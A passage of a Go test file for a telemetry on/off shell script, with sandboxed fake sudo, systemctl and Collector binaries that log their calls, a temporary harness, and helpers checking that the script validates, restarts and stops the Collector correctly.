// Pins the on/off switch of PRD #646 milestone 1, dev/telemetry-switch.sh (issue #646, decision 4): the key
// file alone decides whether the deck and the agents export, so the switch starts or stops the Collector, writes
// or removes the daemon's telemetry.conf drop-in, and asks the user manager to reload. One switch, re-read by
// provisioning and by make deck-restart, is what keeps a drop-in from switching Claude Code's telemetry on with
// nowhere to send it.
//
// The runs are sandboxed: a fake sudo and a fake systemctl first on PATH record what the script asks for, HOME is
// a temporary tree, the key file and the drop-in directory are the script's own variables for the tests, and no
// key is real and no service is touched (CLAUDE.md rule 3).
package devenv_test

import (
	"errors"
	"fmt"
	"io/fs"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"slices"
	"strings"
	"testing"

	"github.com/google/go-cmp/cmp"
)

// The switch's paths (PRD #646 decision 4) and the two variables it reads for the tests, so a run reaches no
// file of this machine's.
const (
	telemetrySwitchScriptPath = "dev/telemetry-switch.sh"
	telemetryKeyFileEnv       = "SHIFT2EU_OTELCOL_ENV"
	telemetryDropinDirEnv     = "SHIFT2EU_TELEMETRY_DROPIN_DIR"
	telemetryDropinName       = "telemetry.conf"
	telemetryCollectorUnit    = "otelcol"

	// telemetryDeckCollectorUnit is the systemd user unit of the per-run resource collector (PRD #646 M2.1): the
	// switch turns it on and off with the system Collector, so nothing samples the runs without the key and
	// nothing keeps a collector started after the key file is gone.
	telemetryDeckCollectorUnit = "dot-agent-deck-collector.service"

	telemetryEndpoint      = "http://127.0.0.1:4318"
	telemetryDropinService = "[Service]"

	// telemetryCollectorWaitEnv is the variable the switch reads for how long to wait, in seconds, for the
	// Collector to come up before it asks the system manager whether it did: the tests set it to 0, so a run whose
	// Collector stays down is a failed check, not a slow one.
	telemetryCollectorWaitEnv = "SHIFT2EU_OTELCOL_WAIT"

	// telemetryCollectorDownEnv makes the fake systemctl answer systemd's "not running" (3) to is-active.
	telemetryCollectorDownEnv = "SHIFT2EU_TEST_ISACTIVE_FAIL"

	// telemetryRestartFailEnv makes the fake systemctl's restart fail, as systemd's does when it cannot start the
	// unit at all.
	telemetryRestartFailEnv = "SHIFT2EU_TEST_RESTART_FAIL"

	// telemetryCollectorFailEnv makes the fake systemctl fail `restart` of the per-run resource collector's user
	// unit, as the user manager does when the unit is not installed yet or not reachable (the first boot's
	// provisioning). The switch's enable of that unit comes first and succeeds, so the run reaches the restart the
	// script reports the failure of.
	telemetryCollectorFailEnv = "SHIFT2EU_TEST_COLLECTOR_FAIL"

	// telemetryCollectorEnableFailEnv makes the fake systemctl fail `enable` of the per-run resource collector's
	// user unit, as the user manager does when the unit file is missing: the switch's enable then fails before its
	// restart runs, which is the other half of the same report.
	telemetryCollectorEnableFailEnv = "SHIFT2EU_TEST_COLLECTOR_ENABLE_FAIL"

	// telemetryTimerFailEnv makes the fake systemctl fail the `--user` call that names
	// go-build-cache-size.timer, as the user manager does when the timer's unit is not there: the
	// machine-metrics switch's run then applies the setting and the configuration but not the timer, which is
	// what it has to report (PR #768, PRD #646 M3).
	telemetryTimerFailEnv = "SHIFT2EU_TEST_TIMER_FAIL"

	// telemetrySudoWriteFailEnv makes the fake sudo fail a write - install, mv or cp - whose destination is the
	// path it names, as replacing that root-owned file fails: a machine-metrics run has then recorded the setting
	// and not installed the live configuration (PR #768, PRD #646 M3).
	telemetrySudoWriteFailEnv = "SHIFT2EU_TEST_SUDO_WRITE_FAIL"

	// telemetrySudoInstallFailEnv makes the fake sudo fail an `install` whose destination starts with the path it
	// names, which is the staged file a writer creates beside the live configuration or the setting (`mktemp
	// <path>.XXXXXX`): both scripts stage their write, so a failure of the install into the staged file is the
	// write that fails before the move does (PR #768, PRD #646 M3, fix round F3).
	telemetrySudoInstallFailEnv = "SHIFT2EU_TEST_SUDO_INSTALL_FAIL"

	// telemetrySudoInstallBlockEnv makes the fake sudo hold the `install` whose destination starts with the path it
	// names until the file telemetrySudoInstallHoldEnv names is there: the run then has a staged file and has not
	// moved it yet, which is the moment a test interrupts it to see what is left (PR #768, PRD #646 M3, fix rounds F3
	// and F4).
	telemetrySudoInstallBlockEnv = "SHIFT2EU_TEST_SUDO_INSTALL_BLOCK"

	// telemetrySudoInstallHoldEnv names the marker file the held install waits for, and the test writes once it has
	// signalled the run: the window the test interrupts the run in is the test's own, not a sleep long enough for a
	// slow machine to miss it. telemetrySudoInstallHoldTenths caps the wait - two minutes, a generous upper bound that
	// keeps a test which never writes the marker from hanging the package, and stays under `go test`'s own timeout -
	// after which the install runs on and the run finishes as it would have.
	telemetrySudoInstallHoldEnv    = "SHIFT2EU_TEST_SUDO_INSTALL_HOLD"
	telemetrySudoInstallHoldTenths = "1200"

	// telemetryCollectorBinEnv and telemetryCollectorConfigEnv are the variables the switch reads for the
	// Collector's binary and its configuration, so a run validates a fake binary and a temporary configuration
	// instead of /usr/local/bin/otelcol-contrib and /etc/shift2eu/otelcol.yaml.
	telemetryCollectorBinEnv    = "SHIFT2EU_OTELCOL_BIN"
	telemetryCollectorConfigEnv = "SHIFT2EU_OTELCOL_CONFIG"

	// telemetryCollectorBinName is the Collector's binary, in the VM and as the fake below is named: the switch
	// runs its `validate` on the configuration before it asks systemd for a restart.
	telemetryCollectorBinName = "otelcol-contrib"

	// telemetryValidateFailEnv makes the fake Collector binary's `validate` fail, as the Collector's own does when
	// it refuses the configuration.
	telemetryValidateFailEnv = "SHIFT2EU_TEST_VALIDATE_FAIL"
)

// telemetryValidateFailure is what the fake binary's `validate` writes to standard error when it refuses the
// configuration, in the shape the Collector writes it: the switch's line may repeat it, and the maintainer reads
// there what the configuration holds wrong.
const telemetryValidateFailure = "the configuration is invalid: service::pipelines: the pipeline exp/tr does not exist"

// telemetryJournalHint is what a failed run's output has to name: the journal of the unit, which is where the
// Collector's own reason for not starting is.
const telemetryJournalHint = "journalctl -u " + telemetryCollectorUnit

// telemetryKeyFileMarker is the content of the key file a run sees: the switch tests that the file exists and
// nothing more, so the marker must never reach its output or a call it makes.
const telemetryKeyFileMarker = "the-key-files-content-must-never-be-read"

// telemetryKeyNames is what the drop-in may never carry: the key's variable, its header and the exporter's headers
// variable. The drop-in is not secret - every agent reads it - so a value under any of these names would hand the key
// to every agent (CLAUDE.md rule 3, PRD #646 decisions 4 and 5).
var telemetryKeyNames = []string{
	"HONEYCOMB",
	"x-honeycomb-team",
	"OTEL_EXPORTER_OTLP_HEADERS",
}

// telemetryContentSwitches is Claude Code's content switches, every one of them off by default: naming one anywhere in
// the provisioning, the switch or the Collector's configuration sets it, and prompts, responses, tool details or raw
// API bodies then reach Honeycomb (PRD #646's Privacy section).
var telemetryContentSwitches = []string{
	"OTEL_LOG_USER_PROMPTS",
	"OTEL_LOG_ASSISTANT_RESPONSES",
	"OTEL_LOG_TOOL_DETAILS",
	"OTEL_LOG_TOOL_CONTENT",
	"OTEL_LOG_MANAGED_SETTINGS",
	"OTEL_LOG_RAW_API_BODIES",
}

// telemetryDropinForbidden is what the drop-in may never carry: the key, its header, and every content switch,
// which would put prompts, responses, tool details or raw API bodies in the data Honeycomb receives.
var telemetryDropinForbidden = slices.Concat(telemetryKeyNames, telemetryContentSwitches)

// telemetryFakeSudo stands in for the VM user's sudo: it records its argv and runs what it was given, so the
// systemctl the script reaches through it is the fake below. The scripts install root-owned files through sudo
// (`install -o root -g root ...`, a `chown`), which no unprivileged test user may do: the fake keeps the write
// and drops only the ownership, so the file and the atomic temp-plus-move the scripts write are the ones the tests
// read, while the ownership itself is pinned as the provisioning's own text.
const telemetryFakeSudo = `#!/bin/sh
{
  printf 'tool=sudo\n'
  for a in "$@"; do printf 'arg=%s\n' "$a"; done
} >> "${SHIFT2EU_TEST_SWITCH_LOG:?set SHIFT2EU_TEST_SWITCH_LOG}"
while [ "$#" -gt 0 ]; do
  case "$1" in
    -n | -E | -H | -k | -S | -A | -b) shift ;;
    --) shift; break ;;
    -*) shift ;;
    *) break ;;
  esac
done
case "$1" in
  chown | chgrp) exit 0 ;;
esac
if [ -n "${` + telemetrySudoWriteFailEnv + `:-}" ]; then
  case "$1" in
    install | mv | cp)
      dst=""
      for a in "$@"; do
        case "$a" in
          -*) ;;
          *) dst="$a" ;;
        esac
      done
      if [ "${dst}" = "${` + telemetrySudoWriteFailEnv + `}" ]; then
        echo "sudo: cannot write ${dst}" >&2
        exit 1
      fi
      ;;
  esac
fi
# The staged write both scripts make: mktemp creates <path>.XXXXXX and the install writes into it. A test that fails
# that install, or holds it, names the live configuration or the setting, which the staged name starts with (PR #768,
# PRD #646 M3, fix round F3).
if [ "$1" = install ]; then
  staged_dst=""
  for a in "$@"; do
    case "$a" in
      -*) ;;
      *) staged_dst="$a" ;;
    esac
  done
  if [ -n "${` + telemetrySudoInstallFailEnv + `:-}" ]; then
    case "${staged_dst}" in
      "${` + telemetrySudoInstallFailEnv + `}"*)
        echo "sudo: cannot write ${staged_dst}" >&2
        exit 1
        ;;
    esac
  fi
  if [ -n "${` + telemetrySudoInstallBlockEnv + `:-}" ]; then
    case "${staged_dst}" in
      "${` + telemetrySudoInstallBlockEnv + `}"*)
        if [ -n "${` + telemetrySudoInstallHoldEnv + `:-}" ]; then
          waited=0
          while [ ! -e "${` + telemetrySudoInstallHoldEnv + `}" ] && [ "${waited}" -lt ` + telemetrySudoInstallHoldTenths + ` ]; do
            sleep 0.1
            waited=$((waited + 1))
          done
        fi
        ;;
    esac
  fi
fi
if [ "$1" = install ]; then
  shift
  mode= src= dst= directory=0
  while [ "$#" -gt 0 ]; do
    case "$1" in
      -o | -g | --owner | --group) shift 2 ;;
      -o* | -g* | --owner=* | --group=*) shift ;;
      -m) mode=$2; shift 2 ;;
      -m*) mode=${1#-m}; shift ;;
      -d) directory=1; shift ;;
      --) shift ;;
      *) if [ -z "${src}" ]; then src=$1; else dst=$1; fi; shift ;;
    esac
  done
  if [ "${directory}" = 1 ]; then exec install -d "${src}"; fi
  if [ -n "${mode}" ]; then exec install -m "${mode}" "${src}" "${dst}"; fi
  exec install "${src}" "${dst}"
fi
exec "$@"
`

// telemetryFakeSystemctl stands in for systemctl of both managers: it records its argv and succeeds, except for
// `is-active`, which answers systemd's "not running" (3) when telemetryCollectorDownEnv is set - a Collector that
// did not come up, without a wait - `restart`, which fails when telemetryRestartFailEnv is set, as it does when
// systemd cannot start the unit, `restart` of the per-run resource collector's unit, which fails when
// telemetryCollectorFailEnv is set, as it does when that unit is not installed or the user manager is not there,
// and `enable` of that unit, which fails when telemetryCollectorEnableFailEnv is set, as it does when the user
// manager finds no unit file of that name, and the `--user` call that names go-build-cache-size.timer, which fails
// when telemetryTimerFailEnv is set.
const telemetryFakeSystemctl = `#!/bin/sh
{
  printf 'tool=systemctl\n'
  for a in "$@"; do printf 'arg=%s\n' "$a"; done
} >> "${SHIFT2EU_TEST_SWITCH_LOG:?set SHIFT2EU_TEST_SWITCH_LOG}"
if [ -n "${` + telemetryTimerFailEnv + `:-}" ]; then
  timer=0
  for a in "$@"; do
    if [ "$a" = "` + otelcolGoBuildCacheTimerUnit + `" ]; then timer=1; fi
  done
  if [ "$timer" = 1 ]; then exit 1; fi
fi
if [ -n "${` + telemetryCollectorEnableFailEnv + `:-}" ]; then
  collector_enable=0
  collector_unit=0
  for a in "$@"; do
    if [ "$a" = enable ]; then collector_enable=1; fi
    case "$a" in
      ` + telemetryDeckCollectorUnit + `|dot-agent-deck-collector) collector_unit=1 ;;
    esac
  done
  if [ "$collector_enable" = 1 ] && [ "$collector_unit" = 1 ]; then exit 1; fi
fi
if [ -n "${` + telemetryCollectorFailEnv + `:-}" ]; then
  collector_restart=0
  collector_unit=0
  for a in "$@"; do
    if [ "$a" = restart ]; then collector_restart=1; fi
    case "$a" in
      ` + telemetryDeckCollectorUnit + `|dot-agent-deck-collector) collector_unit=1 ;;
    esac
  done
  if [ "$collector_restart" = 1 ] && [ "$collector_unit" = 1 ]; then exit 1; fi
fi
if [ -n "${` + telemetryRestartFailEnv + `:-}" ]; then
  for a in "$@"; do
    if [ "$a" = restart ]; then exit 1; fi
  done
fi
if [ -n "${` + telemetryCollectorDownEnv + `:-}" ]; then
  for a in "$@"; do
    if [ "$a" = is-active ]; then exit 3; fi
  done
fi
exit 0
`

// telemetryFakeOtelcol stands in for the Collector's own binary: it records its argv and exits 0, except for
// `validate`, which writes telemetryValidateFailure and exits 1 when telemetryValidateFailEnv is set, as the
// Collector does when it refuses the configuration.
const telemetryFakeOtelcol = `#!/bin/sh
{
  printf 'tool=` + telemetryCollectorBinName + `\n'
  for a in "$@"; do printf 'arg=%s\n' "$a"; done
} >> "${SHIFT2EU_TEST_SWITCH_LOG:?set SHIFT2EU_TEST_SWITCH_LOG}"
if [ -n "${` + telemetryValidateFailEnv + `:-}" ]; then
  for a in "$@"; do
    if [ "$a" = validate ]; then
      echo "` + telemetryValidateFailure + `" >&2
      exit 1
    fi
  done
fi
exit 0
`

// telemetrySwitchHarness is one throwaway tree for a run of the switch: the fakes and their log, a HOME, the
// drop-in directory under it, the key file at a path only the run reaches, and the fake Collector binary with the
// configuration it validates.
type telemetrySwitchHarness struct {
	root      string
	bin       string
	home      string
	log       string
	keyFile   string
	dropinDir string
	dropin    string

	// otelcolBin is the fake Collector's binary, and otelcolConfig the configuration the switch hands its
	// `validate`: both under the tree, so no run reaches /usr/local/bin/otelcol-contrib or /etc/shift2eu.
	otelcolBin    string
	otelcolConfig string

	// otelcolTemplate is the full configuration the switch renders the live one from (PRD #646 M3), and
	// machineMetricsSetting the file whose `on` or `off` says whether the machine metrics are on: both under the
	// tree too, so no run reads /usr/local/lib/shift2eu/telemetry or /etc/shift2eu/machine-metrics of this
	// machine. otelcolLock is the advisory lock the writers of the live configuration and the setting share (PR #768,
	// PRD #646 M3, fix round F3).
	otelcolTemplate       string
	machineMetricsSetting string
	otelcolLock           string

	// extraEnv is what one case adds to the run's environment.
	extraEnv map[string]string
}

// newTelemetrySwitchHarness builds the tree, the two fakes and the fake Collector.
func newTelemetrySwitchHarness(t *testing.T) *telemetrySwitchHarness {
	t.Helper()

	root := t.TempDir()

	h := &telemetrySwitchHarness{
		root:      root,
		bin:       filepath.Join(root, "bin"),
		home:      filepath.Join(root, "home"),
		log:       filepath.Join(root, "calls.log"),
		keyFile:   filepath.Join(root, "etc", "shift2eu", "otelcol.env"),
		dropinDir: filepath.Join(root, "home", ".config", "systemd", "user", "dot-agent-deck.service.d"),

		otelcolBin:    filepath.Join(root, "bin", telemetryCollectorBinName),
		otelcolConfig: filepath.Join(root, "etc", "shift2eu", "otelcol.yaml"),

		otelcolTemplate:       filepath.Join(root, "usr", "local", "lib", "shift2eu", "telemetry", "otelcol.yaml"),
		machineMetricsSetting: filepath.Join(root, "etc", "shift2eu", "machine-metrics"),
		otelcolLock:           filepath.Join(root, "etc", "shift2eu", "otelcol.lock"),
	}

	h.dropin = filepath.Join(h.dropinDir, telemetryDropinName)

	for _, dir := range []string{h.bin, h.home, h.dropinDir, filepath.Join(root, "tmp"), filepath.Dir(h.keyFile), filepath.Dir(h.otelcolTemplate)} {
		if err := os.MkdirAll(dir, 0o700); err != nil {
			t.Fatalf("create %s: %v", dir, err)
		}
	}

	writeFileMode(t, filepath.Join(h.bin, "sudo"), []byte(telemetryFakeSudo), 0o700)
	writeFileMode(t, filepath.Join(h.bin, "systemctl"), []byte(telemetryFakeSystemctl), 0o700)
	writeFileMode(t, h.otelcolBin, []byte(telemetryFakeOtelcol), 0o700)
	// util-linux's flock(1), which the writers take their lock with: the host's own where it has one (the VM's Linux),
	// and this sandbox's fake - a lock nobody holds - on a host without it (macOS), so the rest of the tests still run
	// there (PR #768, PRD #646 M3, fix round F4).
	installOtelcolFlock(t, h.bin)
	// The configuration the switch validates: the fake reads nothing of it, so its content only has to be there.
	writeFileMode(t, h.otelcolConfig, []byte("receivers:\n  otlp: {}\n"), 0o644)
	// The template the switch renders the live configuration from (PRD #646 M3): the repository's own file, with
	// hostmetrics in the metrics pipeline, so the render a setting `off` asks for is the one the VM installs.
	writeFileMode(t, h.otelcolTemplate, []byte(readRepoFile(t, otelcolConfigPath)), 0o644)
	// The lock the switch takes beside the machine-metrics script: root-owned and world-readable in the VM, so the
	// VM user opens it read-only for util-linux's flock(1) (PR #768, PRD #646 M3, fix round F3).
	writeFileMode(t, h.otelcolLock, []byte(""), 0o644)

	return h
}

// env is the environment one run gets: the fakes first on PATH, the harness's HOME and temporary directory, the
// two paths the script documents for its tests, the fake Collector and the configuration it validates, and the
// two switches of the fakes. The wait for the Collector is 0, so a run whose Collector never comes up fails at
// once instead of waiting the switch's default.
func (h *telemetrySwitchHarness) env() map[string]string {
	env := map[string]string{
		"PATH":                      h.bin + ":/usr/local/bin:/usr/bin:/bin",
		"HOME":                      h.home,
		"TMPDIR":                    filepath.Join(h.root, "tmp"),
		telemetryKeyFileEnv:         h.keyFile,
		telemetryDropinDirEnv:       h.dropinDir,
		telemetryCollectorWaitEnv:   "0",
		telemetryCollectorBinEnv:    h.otelcolBin,
		telemetryCollectorConfigEnv: h.otelcolConfig,
		machineMetricsSettingEnv:    h.machineMetricsSetting,
		machineMetricsTemplateEnv:   h.otelcolTemplate,
		otelcolLockEnv:              h.otelcolLock,
		otelcolLockWaitEnv:          "1",
		"SHIFT2EU_TEST_SWITCH_LOG":  h.log,
	}

	for name, value := range h.extraEnv {
		env[name] = value
	}

	return env
}

// fakeBin is the sandbox's fake bin directory, first on the run's PATH (otelcolWriter, PR #768, PRD #646 M3).
func (h *telemetrySwitchHarness) fakeBin() string {
	return h.bin
}

// command builds one run of the switch, not started: a test that watches what a run asks the fakes for, or
// interrupts it, starts the process itself. The switch takes no arguments, so a writer case that names some for the
// machine-metrics script has none here.
func (h *telemetrySwitchHarness) command(t *testing.T, _ ...string) *exec.Cmd {
	t.Helper()

	cmd := exec.Command("sh", scriptPath(t, telemetrySwitchScriptPath))
	cmd.Env = envList(h.env())
	cmd.Dir = h.root

	return cmd
}

// run runs the switch with sh and no arguments.
func (h *telemetrySwitchHarness) run(t *testing.T) (string, string, error) {
	t.Helper()

	return runOtelcolWriter(t, h)
}

// paths are the setting, the live configuration and the lock one run finds (otelcolWriter, PR #768, PRD #646 M3,
// fix round F3).
func (h *telemetrySwitchHarness) paths() (setting, config, lock string) {
	return h.machineMetricsSetting, h.otelcolConfig, h.otelcolLock
}

// setEnv adds one variable to the run's environment (otelcolWriter).
func (h *telemetrySwitchHarness) setEnv(name, value string) {
	if h.extraEnv == nil {
		h.extraEnv = map[string]string{}
	}

	h.extraEnv[name] = value
}

// calls is what the fakes recorded so far (otelcolWriter), in the order they ran.
func (h *telemetrySwitchHarness) calls(t *testing.T) []telemetryRecordedCall {
	t.Helper()

	return telemetryRecordedCalls(t, h.callLog(t))
}

// callLog is what the two fakes recorded so far.
func (h *telemetrySwitchHarness) callLog(t *testing.T) string {
	t.Helper()

	body, err := os.ReadFile(h.log)
	if err != nil {
		if errors.Is(err, fs.ErrNotExist) {
			return ""
		}

		t.Fatalf("read %s: %v", h.log, err)
	}

	return string(body)
}

// sudoCalls and systemctlCalls are the recorded invocations of the two fakes.
func (h *telemetrySwitchHarness) sudoCalls(t *testing.T) [][]string {
	t.Helper()

	return invocations(h.callLog(t), "sudo")
}

func (h *telemetrySwitchHarness) systemctlCalls(t *testing.T) [][]string {
	t.Helper()

	return invocations(h.callLog(t), "systemctl")
}

// telemetryRecordedCall is one invocation a fake recorded: the fake that ran and its argv, in the order it got it.
type telemetryRecordedCall struct {
	tool string
	args []string
}

// telemetryRecordedCalls parses the fakes' shared log into the calls it holds, in the order they ran: the
// Collector's validate and the systemctl calls are two different fakes, and one tool's invocations alone cannot
// tell which of them ran first.
func telemetryRecordedCalls(t *testing.T, log string) []telemetryRecordedCall {
	t.Helper()

	var (
		calls  []telemetryRecordedCall
		cur    telemetryRecordedCall
		inCall bool
	)

	for _, line := range strings.Split(log, "\n") {
		switch {
		case strings.HasPrefix(line, "tool="):
			if inCall {
				calls = append(calls, cur)
			}

			cur, inCall = telemetryRecordedCall{tool: strings.TrimPrefix(line, "tool=")}, true
		case inCall && strings.HasPrefix(line, "arg="):
			cur.args = append(cur.args, strings.TrimPrefix(line, "arg="))
		}
	}

	if inCall {
		calls = append(calls, cur)
	}

	return calls
}

// telemetryCollectorValidatedAt returns where in the run the switch asked the Collector's own binary whether it
// accepts the configuration - `<binary> validate --config <path>`, or --config=<path> - and -1 when it never did.
// The path is the live configuration itself, or the file the run staged beside it under a unique name: since PRD
// #646 M3 the switch renders the live configuration from the template the machine-metrics setting names, and a
// staged render, `sudo mktemp "${otelcol_config}.XXXXXX"`, is the same configuration. Another file of that folder
// is no configuration this run validated (issue #771).
func telemetryCollectorValidatedAt(calls []telemetryRecordedCall, config string) int {
	for i, call := range calls {
		if call.tool != telemetryCollectorBinName || !slices.Contains(call.args, "validate") {
			continue
		}

		if path := telemetryValidatedConfig(call.args); path != "" && telemetryConfigStagedOrLive(path, config) {
			return i
		}
	}

	return -1
}

// telemetryConfigStagedOrLive reports whether path is the live configuration or the file a run stages beside it:
// mktemp's `${otelcol_config}.XXXXXX`, the live configuration's name, a dot and six of mktemp's own characters, and
// no folder of its own. A shorter, longer or nested name is another file of that folder, which no validate of this
// switch runs on.
func telemetryConfigStagedOrLive(path, config string) bool {
	if path == config {
		return true
	}

	staged, ok := strings.CutPrefix(path, config+".")
	if !ok || len(staged) != len("XXXXXX") {
		return false
	}

	return strings.IndexFunc(staged, func(r rune) bool {
		return (r < '0' || r > '9') && (r < 'A' || r > 'Z') && (r < 'a' || r > 'z')
	}) < 0
}

// TestTelemetryCollectorValidatedAt pins where the switch's validate call is found (issue #771): the live
// configuration itself, or the file a run stages beside it under a unique name - and no other file of that folder,
// which the matcher that compared folders alone accepted, so a run that validated the template beside the live
// configuration passed while otelcol restarted on whatever the staged file held.
func TestTelemetryCollectorValidatedAt(t *testing.T) {
	t.Parallel()

	const config = "/etc/shift2eu/otelcol.yaml"

	for _, tc := range []struct {
		name string
		path string // the path one validate call names
		want int    // the call's place in the run, and -1 when the matcher finds no validate of the configuration
	}{
		{name: "the live configuration itself", path: config, want: 0},
		// `sudo mktemp "${otelcol_config}.XXXXXX"`, which the switch stages a render in when it differs from the
		// live configuration (PRD #646 M3).
		{name: "the file the run staged beside the live configuration", path: config + ".a1b2c3", want: 0},
		{name: "another configuration of the same folder", path: "/etc/shift2eu/otelcol-template.yaml", want: -1},
		{name: "a directory beside the live configuration", path: config + ".d/otelcol.yaml", want: -1},
		{name: "a configuration of another folder", path: "/tmp/telemetry-switch.ab12cd/otelcol.yaml", want: -1},
	} {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()

			calls := []telemetryRecordedCall{{tool: telemetryCollectorBinName, args: []string{"validate", "--config", tc.path}}}

			if got := telemetryCollectorValidatedAt(calls, config); got != tc.want {
				t.Errorf("telemetryCollectorValidatedAt reports %d for a validate of %s against the live configuration %s, want %d: the switch validates that configuration or the file it stages beside it, and the run that validated any other file of the folder found no validate of the configuration it started otelcol on (PRD #646 M3, issue #771)",
					got, tc.path, config, tc.want)
			}
		})
	}
}

// telemetrySwitchLinePrefix is what every line the switch writes about itself starts with: its own name, so a
// maintainer reading a make deck-restart reads which script said it - the render and the lock are the machine-metrics
// script's functions too (issue #771).
const telemetrySwitchLinePrefix = "telemetry-switch: "

// telemetryTimerStopCalled reports whether the run asked the user manager to stop go-build-cache-size.timer: `stop`,
// or `disable`, which stops a running timer as well as keeping it from the next login, with or without --now
// (PRD #646 M3.2, issue #771).
func telemetryTimerStopCalled(calls [][]string) bool {
	return slices.ContainsFunc(calls, func(args []string) bool {
		return slices.Contains(args, "stop") || slices.Contains(args, "disable")
	})
}

// telemetryValidatedConfig returns the configuration a validate call names, with --config <path> as well as
// --config=<path>, and the empty string when the call names none.
func telemetryValidatedConfig(args []string) string {
	for i, arg := range args {
		if arg == "--config" && i+1 < len(args) {
			return args[i+1]
		}

		if path, ok := strings.CutPrefix(arg, "--config="); ok {
			return path
		}
	}

	return ""
}

// telemetryCollectorValidatedThroughSudo reports whether a sudo call names the Collector's binary: the switch
// validates the configuration as the VM user, before it asks sudo to restart the system unit, so a configuration
// the Collector refuses never reaches systemd at all.
func telemetryCollectorValidatedThroughSudo(calls []telemetryRecordedCall, bin string) bool {
	for _, call := range calls {
		if call.tool == "sudo" && slices.Contains(call.args, bin) {
			return true
		}
	}

	return false
}

// telemetryCollectorRestartedAt returns where in the run the switch asked the system manager to (re)start the
// Collector, and -1 when it did not.
func telemetryCollectorRestartedAt(calls []telemetryRecordedCall) int {
	for i, call := range calls {
		if call.tool != "systemctl" {
			continue
		}

		if !slices.Contains(call.args, "restart") && !slices.Contains(call.args, "start") {
			continue
		}

		if slices.Contains(call.args, telemetryCollectorUnit) || slices.Contains(call.args, telemetryCollectorUnit+".service") {
			return i
		}
	}

	return -1
}

// telemetryValidateFailureNamed reports whether one line of output names the configuration's validation: a line
// that holds the Collector's own message or the word for what it did, and the path of the configuration it
// refused. The switch's own failure line has to say which of the two failed - the unit or the configuration -
// because the maintainer fixes the other one for each.
func telemetryValidateFailureNamed(output, config string) bool {
	for _, line := range strings.Split(output, "\n") {
		if strings.Contains(line, config) && strings.Contains(strings.ToLower(line), "validat") {
			return true
		}
	}

	return false
}

// telemetryCollectorCalled reports whether one recorded call runs `systemctl <verb>` on the Collector, through
// sudo (the system unit) or directly (the user manager). The unit may be spelled with or without .service.
func telemetryCollectorCalled(calls [][]string, verb string) bool {
	for _, args := range calls {
		if !slices.Contains(args, "systemctl") || !slices.Contains(args, verb) {
			continue
		}

		if slices.Contains(args, telemetryCollectorUnit) || slices.Contains(args, telemetryCollectorUnit+".service") {
			return true
		}
	}

	return false
}

// telemetryDeckCollectorUserCalls returns the argv of every recorded call that asks the user manager (--user)
// for something of the per-run resource collector's unit, in the order they ran. The unit may be spelled with or
// without .service.
func telemetryDeckCollectorUserCalls(calls [][]string) [][]string {
	var found [][]string

	for _, args := range calls {
		if !slices.Contains(args, "--user") || !telemetryDeckCollectorUnitNamed(args) {
			continue
		}

		found = append(found, args)
	}

	return found
}

// telemetryDeckCollectorUnitNamed reports whether one call's argv names the per-run resource collector's unit.
func telemetryDeckCollectorUnitNamed(args []string) bool {
	return slices.Contains(args, telemetryDeckCollectorUnit) ||
		slices.Contains(args, strings.TrimSuffix(telemetryDeckCollectorUnit, ".service"))
}

// telemetryDeckCollectorCalled reports whether one of the user-manager calls names one of the verbs.
func telemetryDeckCollectorCalled(calls [][]string, verbs ...string) bool {
	return slices.ContainsFunc(calls, func(args []string) bool {
		return slices.ContainsFunc(verbs, func(verb string) bool { return slices.Contains(args, verb) })
	})
}

// telemetryDeckCollectorStartedAt returns where in the run the switch enabled or started the per-run resource
// collector through the user manager, and -1 when it did not.
func telemetryDeckCollectorStartedAt(calls []telemetryRecordedCall) int {
	for i, call := range calls {
		if call.tool != "systemctl" || !slices.Contains(call.args, "--user") || !telemetryDeckCollectorUnitNamed(call.args) {
			continue
		}

		for _, verb := range []string{"enable", "start", "restart", "--now"} {
			if slices.Contains(call.args, verb) {
				return i
			}
		}
	}

	return -1
}

// telemetryCollectorStatusChecked reports whether one recorded call asks the system manager, after the Collector's
// restart (or start), whether the unit is running: `systemctl is-active --quiet otelcol`, or -q, which answers
// with its exit status alone. A restart that returned says only that systemd started the unit.
func telemetryCollectorStatusChecked(calls [][]string) bool {
	restarted := false

	for _, args := range calls {
		if !slices.Contains(args, "systemctl") {
			continue
		}

		if !slices.Contains(args, telemetryCollectorUnit) && !slices.Contains(args, telemetryCollectorUnit+".service") {
			continue
		}

		switch {
		case slices.Contains(args, "restart"), slices.Contains(args, "start"):
			restarted = true
		case slices.Contains(args, "is-active"):
			if restarted && (slices.Contains(args, "--quiet") || slices.Contains(args, "-q")) {
				return true
			}
		}
	}

	return false
}

// telemetryCollectorStoppedAfter reports whether one recorded call runs `systemctl stop` on the Collector after the
// call that showed it failed - the `restart` that returned non-zero, or the `is-active` that answered "not
// running". A Collector that is left failed stays under Restart=on-failure, so systemd starts it again every
// RestartSec and it crash-loops on the configuration it refuses.
func telemetryCollectorStoppedAfter(calls [][]string, failedVerb string) bool {
	failedAt, stoppedAt := -1, -1

	for i, args := range calls {
		if !slices.Contains(args, "systemctl") {
			continue
		}

		if !slices.Contains(args, telemetryCollectorUnit) && !slices.Contains(args, telemetryCollectorUnit+".service") {
			continue
		}

		switch {
		case slices.Contains(args, failedVerb):
			failedAt = i
		case slices.Contains(args, "stop"):
			stoppedAt = i
		}
	}

	return failedAt >= 0 && stoppedAt > failedAt
}

// telemetryUserManagerReloaded reports whether one recorded call asks the user manager to reload its units.
func telemetryUserManagerReloaded(calls [][]string) bool {
	for _, args := range calls {
		if slices.Contains(args, "--user") && slices.Contains(args, "daemon-reload") {
			return true
		}
	}

	return false
}

// telemetryDropinEnvironment returns the NAME=value assignments of a drop-in's Environment= lines.
func telemetryDropinEnvironment(t *testing.T, body string) map[string]string {
	t.Helper()

	values := map[string]string{}

	for _, line := range strings.Split(body, "\n") {
		line = strings.TrimSpace(line)

		rest, ok := strings.CutPrefix(line, "Environment=")
		if !ok {
			continue
		}

		for _, assignment := range strings.Fields(strings.Trim(rest, `"'`)) {
			name, value, ok := strings.Cut(assignment, "=")
			if !ok || name == "" {
				continue
			}

			values[name] = strings.Trim(value, `"'`)
		}
	}

	return values
}

// telemetrySwitchFailure names the condition a case expects the switch to fail on, for the message that reports a run
// which exited zero: the Collector's own validate refused the configuration, the restart that would have started the
// unit failed, or the restart returned and the is-active after it answered that the Collector is not running. A case
// that expects a failure names one of them; the last line is the message of a case that names none.
func telemetrySwitchFailure(validateFails, restartFails, collectorDown bool) string {
	switch {
	case validateFails:
		return "the Collector's own validate refused the configuration"
	case restartFails:
		return "the restart that would have started the Collector failed"
	case collectorDown:
